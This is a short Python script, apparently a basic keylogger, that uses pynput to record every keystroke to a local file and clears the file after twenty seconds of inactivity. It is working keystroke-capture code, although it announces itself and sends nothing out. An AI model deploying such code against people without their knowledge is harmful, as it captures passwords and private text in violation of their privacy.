import os.path
from pynput.keyboard import Listener
import time

FILENAME = "keystrokes.txt"
TIMEOUT = 20  # Timeout in seconds

last_keystroke_time = time.time()

def on_press(key):
    global last_keystroke_time
    last_keystroke_time = time.time()  # Update timestamp on keypress

    with open(FILENAME, "a") as f:
        try:
            f.write(key.char)
        except AttributeError:
            f.write(f'<{key}>')

def clear_if_inactive():
    global last_keystroke_time
    if time.time() - last_keystroke_time > TIMEOUT:
        with open(FILENAME, "w"):  # Clear the file
            pass

# Check if the file exists
if not os.path.exists(FILENAME):
    with open(FILENAME, "w") as f:
        print("File keystrokes.txt created")
else:
    print("File keystrokes.txt already exists")

# Start the keystroke listener
with Listener(on_press=on_press) as listener:
    while True:  # Continuously check for inactivity
        clear_if_inactive()
        time.sleep(1)  # Check every 1 second
